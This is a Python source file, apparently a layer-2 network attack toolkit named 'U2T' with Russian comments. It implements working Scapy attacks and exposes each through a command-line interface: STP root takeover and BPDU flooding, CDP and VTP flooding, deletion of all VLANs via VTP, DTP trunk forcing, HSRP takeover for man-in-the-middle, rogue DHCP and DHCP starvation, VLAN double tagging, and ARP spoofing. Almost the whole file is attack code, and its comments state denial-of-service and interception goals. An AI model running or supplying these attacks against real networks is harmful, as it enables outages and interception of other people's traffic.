#!/usr/bin/env python3

import os
import sys
import time
import struct
import random
import socket
import threading
import argparse
from scapy.all import (
    Ether, ARP, Dot1Q, IP, UDP, TCP, ICMP, BOOTP, DHCP, Raw,
    send, sendp, srp, sniff, get_if_hwaddr, get_if_addr, get_if_list,
    RandMAC, conf
)
from scapy.layers.hsrp import HSRP
from scapy.layers.l2 import LLC, SNAP

conf.verb = 0
#получаем все мак адреса для arp спуфинга
def get_mac_by_arp(interface, ip):
    try:
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip),
                     timeout=2, iface=interface, verbose=False) #Широковещательные кадры
        if ans:
            return ans[0][1].hwsrc
    except:
        pass
    return None
#так как мы не сволочи какие нибудь, то после спуфинга подкинем нормальных мак адресов
def restore_arp(target_ip, gateway_ip, target_mac, gateway_mac, interface):
    my_mac = get_if_hwaddr(interface)
    pkt1 = ARP(op=2, psrc=gateway_ip, pdst=target_ip, hwdst=target_mac, hwsrc=gateway_mac)
    pkt2 = ARP(op=2, psrc=target_ip, pdst=gateway_ip, hwdst=gateway_mac, hwsrc=target_mac)
    for _ in range(5):
        send(pkt1, verbose=False)
        send(pkt2, verbose=False)
        time.sleep(0.2)

# АТАКИ
#Попытка стать корневым коммутатором 
def stp_root_bridge_takeover(interface, priority=0):
    print(f"[STP] Попытка стать Root Bridge с приоритетом {priority}")
    dst_mac = "01:80:c2:00:00:00" #Мак адрес STP 
    src_mac = get_if_hwaddr(interface)
    #Ручная склейка пакета так как скапи не хотел рабоать
    """ Длина кадра 38 байт
    Протоколы отправители и получатели STP так что 0х42 контрол 0х03 тоже для  стп и низкий приоритет так как мы мост
    """
    bpdu = (
        bytes.fromhex(dst_mac.replace(':', '')) +
        bytes.fromhex(src_mac.replace(':', '')) +
        struct.pack('!H', 0x0026) +
        struct.pack('!BBB', 0x42, 0x42, 0x03) +
        struct.pack('!HHBB', 0x0000, 0x00, 0x00, 0x00) +
        struct.pack('!Q', (priority << 48) | int(src_mac.replace(':', ''), 16)) +
        struct.pack('!I', 0) +
        struct.pack('!Q', (priority << 48) | int(src_mac.replace(':', ''), 16)) +
        struct.pack('!H', 0x8001) +
        struct.pack('!H', 0) + struct.pack('!H', 20*256) +
        struct.pack('!H', 2*256) + struct.pack('!H', 15*256)
    )
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    sock.bind((interface, 0))
    for _ in range(10):
        sock.send(bpdu)
        time.sleep(1)
    sock.close()
    print("[STP] BPDU отправлены")
#Флудик мусором, чтобы топология постоянно перестраивалась и случился DoS
def stp_bpdu_flood(interface, duration=30):
    print(f"[STP] Флуд BPDU в течение {duration} секунд")
    dst_mac = "01:80:c2:00:00:00"
    src_mac = get_if_hwaddr(interface)
    bpdu = (
        bytes.fromhex(dst_mac.replace(':', '')) +
        bytes.fromhex(src_mac.replace(':', '')) +
        struct.pack('!H', 0x0026) +
        struct.pack('!BBB', 0x42, 0x42, 0x03) +
        struct.pack('!HHBB', 0x0000, 0x00, 0x00, 0x00) +
        bytes(35)
    )
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    sock.bind((interface, 0))
    end = time.time() + duration
    cnt = 0
    while time.time() < end:
        sock.send(bpdu)
        cnt += 1
    sock.close()
    print(f"[STP] Отправлено {cnt} кадров")
#Тоже дос только CDP
def cdp_flood(interface, duration=30):
    print(f"[CDP] Флуд CDP {duration} секунд")
    cdp_mac = "01:00:0c:cc:cc:cc"
    src_mac = get_if_hwaddr(interface)
    base = (
        bytes.fromhex(cdp_mac.replace(':', '')) +
        bytes.fromhex(src_mac.replace(':', '')) +
        struct.pack('!H', 0x2000) +
        struct.pack('!BBH', 0x02, 180, 0x0000)
    )
    device_id = b"FAKE_" + str(random.randint(1,9999)).encode()
    tlv = (
        struct.pack('!H', 0x0001) + struct.pack('!H', len(device_id)+4) + device_id +
        struct.pack('!H', 0x0002) + struct.pack('!H', 12) + struct.pack('!I', 1) + bytes(4) +
        struct.pack('!H', 0x0003) + struct.pack('!H', 8) + b"Fa0/1" +
        struct.pack('!H', 0x0004) + struct.pack('!H', 8) + struct.pack('!I', 0x29) +
        struct.pack('!H', 0x0005) + struct.pack('!H', 30) + b"Cisco IOS Software" +
        struct.pack('!H', 0x0006) + struct.pack('!H', 20) + b"cisco WS-C2960-24TT-L" +
        struct.pack('!H', 0x0000) + struct.pack('!H', 4)
    )
    frame = base + tlv
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    sock.bind((interface, 0))
    end = time.time() + duration
    cnt = 0
    while time.time() < end:
        sock.send(frame)
        cnt += 1
    sock.close()
    print(f"[CDP] Отправлено {cnt} пакетов")
#Смена убеждений порта на транк 
def dtp_force_trunk(interface):
    print("[DTP] Попытка принудительного trunk")
    dst = "01:00:0c:cc:cc:cc"
    src = get_if_hwaddr(interface)
    pkt = Ether(src=src, dst=dst)/Dot1Q(vlan=1)/LLC(dsap=0xAA, ssap=0xAA, ctrl=3)/SNAP(OUI=0x00000C, code=0x2004)/Raw(b"\x01")
    for _ in range(5):
        sendp(pkt, iface=interface, verbose=False)
        time.sleep(1)
    print("[DTP] DTP-пакеты отправлены")
#Чтобы дудосить вланы доп метод для формирвопания втп
def vtp_summary(domain, revision, updater_ip, followers=0):
    dom = domain.encode()[:32].ljust(32, b'\x00')
    rev = struct.pack('<I', revision)
    hdr = struct.pack('!BBB', 1, 1, followers) + rev + struct.pack('!B', len(domain))
    ts = b'\x00'*12
    md5 = b'\x00'*16
    return hdr + dom + socket.inet_aton(updater_ip) + ts + md5
#После summary подробнеая инфа тоже для атак
def vtp_subset(domain, revision, vlan_id, vlan_name):
    dom = domain.encode()[:32].ljust(32, b'\x00')
    rev = struct.pack('<I', revision)
    hdr = struct.pack('!BBB', 1, 2, 1) + rev + struct.pack('!B', len(domain))
    name = vlan_name.encode()[:32].ljust(32, b'\x00')
    info = struct.pack('!H', 45) + struct.pack('!B', 1) + struct.pack('!H', vlan_id) + struct.pack('!I', 1500) + struct.pack('!I', 0x8100) + name
    term = struct.pack('!H', 0)
    return hdr + dom + info + term
#Отправка втп
def send_vtp(iface, payload):
    pkt = Ether(dst="01:00:0c:cc:cc:cc", src=get_if_hwaddr(iface), type=0x2003)/Raw(payload)
    sendp(pkt, iface=iface, verbose=False)
#Сносим все влан
def vtp_delete_all(interface, domain="LAB", revision=0xFFFFFFFF):
    print(f"[VTP] Удаление всех VLAN (домен {domain}, revision {revision})")
    payload = vtp_summary(domain, revision, "10.0.0.1")
    for _ in range(3):
        send_vtp(interface, payload)
        time.sleep(0.5)
#Добавляем свой влан
def vtp_add_vlan(interface, vlan_id, vlan_name, domain="LAB", revision=100):
    print(f"[VTP] Добавление VLAN {vlan_id} '{vlan_name}'")
    send_vtp(interface, vtp_summary(domain, revision, "10.0.0.1", followers=1))
    time.sleep(0.2)
    send_vtp(interface, vtp_subset(domain, revision, vlan_id, vlan_name))
#Флудик чтобы был отказ в обслудивании
def vtp_flood(interface, domain="LAB", duration=30):
    print(f"[VTP] DoS флуд {duration} секунд")
    end = time.time() + duration
    rev = 1
    cnt = 0
    while time.time() < end:
        send_vtp(interface, vtp_summary(domain, rev, "10.0.0.1"))
        rev += 1
        cnt += 1
        time.sleep(0.2)
    print(f"[VTP] Отправлено {cnt} пакетов")
#MITM
def hsrp_become_active(interface, virtual_ip, priority=255, group=1):
    print(f"[HSRP] Становимся активным для {virtual_ip}, приоритет {priority}")
    pkt = Ether(dst="01:00:5e:00:00:28")/IP(src="0.0.0.0", dst="224.0.0.2")/UDP(sport=2029, dport=2029)/HSRP(version=2, opcode=0, state=16, priority=priority, group=group, virtualIP=virtual_ip, auth=b"cisco\x00\x00\x00")
    try:
        sendp(pkt, iface=interface, loop=1, inter=2, verbose=False)
    except KeyboardInterrupt:
        print("\n[HSRP] Остановлено")
#Флудик
def hsrp_flood(interface, group=1, count=500):
    print(f"[HSRP] DoS флуд {count} пакетов")
    for i in range(count):
        pkt = Ether(dst="01:00:5e:00:00:28")/IP(src="0.0.0.0", dst="224.0.0.2")/UDP(sport=2029, dport=2029)/HSRP(version=2, opcode=0, state=14, holdtime=0, priority=255, group=group, virtualIP="192.168.1.1", auth=b"cisco\x00\x00\x00")
        sendp(pkt, iface=interface, verbose=False)
        time.sleep(0.05)
    print("[HSRP] Завершено")
#Крутой MITM
def hsrp_mitm(interface, virtual_ip, attacker_ip):
    print(f"[HSRP] MITM через HSRP для {virtual_ip}")
    os.system("sysctl -w net.ipv4.ip_forward=1")
    t = threading.Thread(target=hsrp_become_active, args=(interface, virtual_ip, 255, 1), daemon=True)
    t.start()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[HSRP] MITM остановлен")
#MITM
def dhcp_rogue(interface, gateway, dns, server_ip="192.168.1.5"):
    print(f"[DHCP] Rogue сервер (шлюз {gateway}, DNS {dns})")
    def handle(pkt):
        if DHCP in pkt and pkt[DHCP].options[0][1] == 1:
            offer = Ether(dst=pkt[Ether].src)/IP(src=server_ip, dst="255.255.255.255")/UDP(sport=67, dport=68)/BOOTP(op=2, yiaddr="192.168.1.100", siaddr=server_ip, chaddr=pkt[BOOTP].chaddr)/DHCP(options=[("message-type","offer"),("router",gateway),("dns",dns),("subnet_mask","255.255.255.0"),("lease_time",86400),"end"])
            sendp(offer, iface=interface, verbose=False)
            print("[DHCP] Offer отправлен")
    sniff(iface=interface, filter="udp and port 67", prn=handle, store=0)
#Исчерпание пула адресов
def dhcp_starvation(interface, count=1000):
    print(f"[DHCP] Истощение пула, {count} запросов")
    for i in range(count):
        mac = RandMAC()
        pkt = Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")/IP(src="0.0.0.0", dst="255.255.255.255")/UDP(sport=68, dport=67)/BOOTP(chaddr=mac)/DHCP(options=[("message-type","discover"),"end"])
        sendp(pkt, iface=interface, verbose=False)
        time.sleep(0.01)
    print("[DHCP] Готово")
#Еще один mitm только уже через ACK
def dhcp_mitm(interface, gateway, dns, server_ip="192.168.1.5"):
    print(f"[DHCP] MITM через DHCP ACK (шлюз {gateway})")
    def handle(pkt):
        if DHCP in pkt and pkt[DHCP].options[0][1] == 3:
            ack = Ether(dst=pkt[Ether].src)/IP(src=server_ip, dst="255.255.255.255")/UDP(sport=67, dport=68)/BOOTP(op=2, yiaddr=pkt[BOOTP].yiaddr, siaddr=server_ip, chaddr=pkt[BOOTP].chaddr)/DHCP(options=[("message-type","ack"),("router",gateway),("dns",dns),("subnet_mask","255.255.255.0"),("lease_time",86400),"end"])
            sendp(ack, iface=interface, verbose=False)
            print("[DHCP] ACK отправлен")
    sniff(iface=interface, filter="udp and port 67", prn=handle, store=0)
#Разнюхать изолированный сегмент
def dot1q_double_tagging(interface, outer_vlan, inner_vlan, target_ip):
    print(f"[802.1Q] Double tagging: {outer_vlan} -> {inner_vlan}, цель {target_ip}")
    pkt = Ether(src=get_if_hwaddr(interface), dst="ff:ff:ff:ff:ff:ff")/Dot1Q(vlan=outer_vlan)/Dot1Q(vlan=inner_vlan)/IP(dst=target_ip)/ICMP()
    sendp(pkt, iface=interface, verbose=False)
    print("[802.1Q] Пакет отправлен")
#Перенаправление трафика
def dot1q_arp_poisoning(interface, vlan_id, target_ip, spoof_ip):
    print(f"[802.1Q] ARP poisoning в VLAN {vlan_id}: {target_ip} <- {spoof_ip}")
    pkt = Ether(src=get_if_hwaddr(interface), dst="ff:ff:ff:ff:ff:ff")/Dot1Q(vlan=vlan_id)/ARP(op=2, psrc=spoof_ip, pdst=target_ip, hwsrc=get_if_hwaddr(interface))
    for _ in range(5):
        sendp(pkt, iface=interface, verbose=False)
        time.sleep(1)
    print("[802.1Q] ARP poisoning завершён")
#Притворство коммутатором
def dot1q_switch_spoofing(interface, native_vlan=1):
    print("[802.1Q] Switch spoofing (DTP)")
    dtp_payload = b"\x01"
    pkt = Ether(dst="01:00:0c:cc:cc:cc", src=get_if_hwaddr(interface))/Dot1Q(vlan=native_vlan)/LLC(dsap=0xAA, ssap=0xAA, ctrl=3)/SNAP(OUI=0x00000C, code=0x2004)/Raw(dtp_payload)
    for _ in range(5):
        sendp(pkt, iface=interface, verbose=False)
        time.sleep(1)
    print("[802.1Q] DTP отправлен")
#MITM L2
def arp_spoof(interface, target_ip, gateway_ip, duration=60):
    print(f"[ARP] Спуфинг {target_ip} <-> {gateway_ip}")
    target_mac = get_mac_by_arp(interface, target_ip) or "ff:ff:ff:ff:ff:ff"
    gateway_mac = get_mac_by_arp(interface, gateway_ip) or "ff:ff:ff:ff:ff:ff"
    my_mac = get_if_hwaddr(interface)
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
    def spoof():
        end = time.time() + duration
        while time.time() < end:
            send(ARP(op=2, psrc=gateway_ip, pdst=target_ip, hwdst=target_mac, hwsrc=my_mac), verbose=False)
            send(ARP(op=2, psrc=target_ip, pdst=gateway_ip, hwdst=gateway_mac, hwsrc=my_mac), verbose=False)
            time.sleep(0.5)
    t = threading.Thread(target=spoof)
    t.start()
    try:
        t.join()
    except KeyboardInterrupt:
        print("\n[ARP] Прервано")
    finally:
        restore_arp(target_ip, gateway_ip, target_mac, gateway_mac, interface)
        os.system("echo 0 > /proc/sys/net/ipv4/ip_forward")
#Сканиролвание сети
def scan_arp(interface, network, vendor=None):
    """Сканирование сети через ARP с опциональным фильтром по OUI."""
    vendor_msg = f" (фильтр: {vendor})" if vendor else ""
    print(f"[SCAN] ARP-сканирование сети {network}{vendor_msg}")
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=network), timeout=3, iface=interface, verbose=False)
    
    if vendor:
        # Если указан вендор, используем предопределённые OUI
        oui_map = {
            'cisco': ["00:0d:28", "00:0f:8f", "00:14:1c", "00:1c:0e", "00:1d:45"],
            'vmware': ["00:0c:29", "00:50:56", "00:05:69"],
            'intel': ["00:1b:21", "00:1c:c0", "00:1e:67"],
            'hp': ["00:1b:78", "00:1c:c4", "00:1e:0b"],
        }
        oui_list = oui_map.get(vendor.lower(), [])
        if not oui_list:
            print(f"[!] Неизвестный вендор '{vendor}'. Показываю все устройства.")
            oui_list = None
    else:
        oui_list = None

    found = 0
    for _, rcv in ans:
        mac = rcv.hwsrc
        if oui_list is None or any(mac.startswith(oui) for oui in oui_list):
            print(f"[SCAN] {rcv.psrc} -> {mac}")
            found += 1
    print(f"[SCAN] Найдено устройств: {found}")


# БАННЕР 

BANNER = r"""
██╗   ██╗██████╗ ████████╗
██║   ██║╚════██╗╚══██╔══╝
██║   ██║ █████╔╝   ██║   
██║   ██║██╔═══╝    ██║   
╚██████╔╝███████╗   ██║   
 ╚═════╝ ╚══════╝   ╚═╝   
   U²T  Universal L2 Tester
       made with """ + "\033[91m<3\033[0m"

#  ПАРСЕР АРГУМЕНТОВ

def main():
    print(BANNER)
    if os.geteuid() != 0:
        print("[!] Требуются права root. Запустите с sudo.")
        sys.exit(1)

    parser = argparse.ArgumentParser(description="U2T - инструмент для крутых девчонок", add_help=False)
    parser.add_argument("-i", "--interface", help="Сетевой интерфейс")
    parser.add_argument("-t", "--target", help="Целевой IP")
    parser.add_argument("-g", "--gateway", help="IP шлюза")
    parser.add_argument("-d", "--duration", type=int, default=30, help="Длительность атаки в секундах")
    parser.add_argument("-c", "--count", type=int, default=1000, help="Количество пакетов")
    parser.add_argument("--vlan", type=int, help="Номер VLAN")
    parser.add_argument("--outer-vlan", type=int, default=1, help="Внешний VLAN для double tagging")
    parser.add_argument("--inner-vlan", type=int, default=100, help="Внутренний VLAN для double tagging")
    parser.add_argument("--priority", type=int, default=0, help="Приоритет (STP/HSRP)")
    parser.add_argument("--domain", default="LAB", help="VTP домен")
    parser.add_argument("--revision", type=lambda x: int(x,0), default=0xFFFFFFFF, help="VTP revision")
    parser.add_argument("--dns", default="8.8.8.8", help="DNS сервер для DHCP")
    parser.add_argument("-h", "--help", action="store_true", help="Показать справку")
    parser.add_argument("--vendor", help="Фильтр по производителю (cisco, vmware, intel, hp)")

    # Группа типов атак
    group = parser.add_mutually_exclusive_group(required=False)
    group.add_argument("--stp-root", action="store_true", help="Захват Root Bridge (STP)")
    group.add_argument("--stp-flood", action="store_true", help="Флуд BPDU (STP DoS)")
    group.add_argument("--cdp-flood", action="store_true", help="Флуд CDP")
    group.add_argument("--dtp-force", action="store_true", help="Принудительный trunk (DTP)")
    group.add_argument("--vtp-delete", action="store_true", help="Удаление всех VLAN (VTP)")
    group.add_argument("--vtp-add", action="store_true", help="Добавление VLAN (VTP)")
    group.add_argument("--vtp-flood", action="store_true", help="Флуд VTP (DoS)")
    group.add_argument("--hsrp-active", action="store_true", help="Стать активным HSRP")
    group.add_argument("--hsrp-flood", action="store_true", help="Флуд HSRP")
    group.add_argument("--hsrp-mitm", action="store_true", help="MITM через HSRP")
    group.add_argument("--dhcp-rogue", action="store_true", help="Rogue DHCP сервер")
    group.add_argument("--dhcp-starve", action="store_true", help="Истощение DHCP пула")
    group.add_argument("--dhcp-mitm", action="store_true", help="MITM через DHCP ACK")
    group.add_argument("--dot1q-double", action="store_true", help="Double tagging VLAN hopping")
    group.add_argument("--dot1q-arp", action="store_true", help="ARP poisoning в VLAN")
    group.add_argument("--dot1q-spoof", action="store_true", help="Switch spoofing (DTP)")
    group.add_argument("--arp-spoof", action="store_true", help="ARP спуфинг")
    group.add_argument("--scan", action="store_true", help="Сканирование сети")

    args = parser.parse_args()

    if args.help:
        parser.print_help()
        sys.exit(0)

    iface = args.interface

    # Вызов соответствующей функции
    if args.stp_root:
        stp_root_bridge_takeover(iface, args.priority)
    elif args.stp_flood:
        stp_bpdu_flood(iface, args.duration)
    elif args.cdp_flood:
        cdp_flood(iface, args.duration)
    elif args.dtp_force:
        dtp_force_trunk(iface)
    elif args.vtp_delete:
        vtp_delete_all(iface, args.domain, args.revision)
    elif args.vtp_add:
        if not args.target or not args.vlan:
            print("[!] Укажите --vlan и --target (имя VLAN)")
            sys.exit(1)
        vtp_add_vlan(iface, args.vlan, args.target, args.domain, args.revision)
    elif args.vtp_flood:
        vtp_flood(iface, args.domain, args.duration)
    elif args.hsrp_active:
        if not args.target:
            print("[!] Укажите --target (Virtual IP)")
            sys.exit(1)
        hsrp_become_active(iface, args.target, args.priority)
    elif args.hsrp_flood:
        hsrp_flood(iface, count=args.count)
    elif args.hsrp_mitm:
        if not args.target:
            print("[!] Укажите --target (Virtual IP)")
            sys.exit(1)
        hsrp_mitm(iface, args.target, args.gateway or get_if_addr(iface))
    elif args.dhcp_rogue:
        if not args.gateway:
            print("[!] Укажите --gateway")
            sys.exit(1)
        dhcp_rogue(iface, args.gateway, args.dns)
    elif args.dhcp_starve:
        dhcp_starvation(iface, args.count)
    elif args.dhcp_mitm:
        if not args.gateway:
            print("[!] Укажите --gateway")
            sys.exit(1)
        dhcp_mitm(iface, args.gateway, args.dns)
    elif args.dot1q_double:
        if not args.target:
            print("[!] Укажите --target")
            sys.exit(1)
        dot1q_double_tagging(iface, args.outer_vlan, args.inner_vlan, args.target)
    elif args.dot1q_arp:
        if not args.target or not args.gateway:
            print("[!] Укажите --target и --gateway (spoof IP)")
            sys.exit(1)
        dot1q_arp_poisoning(iface, args.vlan or 1, args.target, args.gateway)
    elif args.dot1q_spoof:
        dot1q_switch_spoofing(iface, args.vlan or 1)
    elif args.arp_spoof:
        if not args.target or not args.gateway:
            print("[!] Укажите --target и --gateway")
            sys.exit(1)
        arp_spoof(iface, args.target, args.gateway, args.duration)
    elif args.scan:
        scan_arp(iface, args.target or "192.168.1.0/24", vendor=args.vendor)

if __name__ == "__main__":
    main()
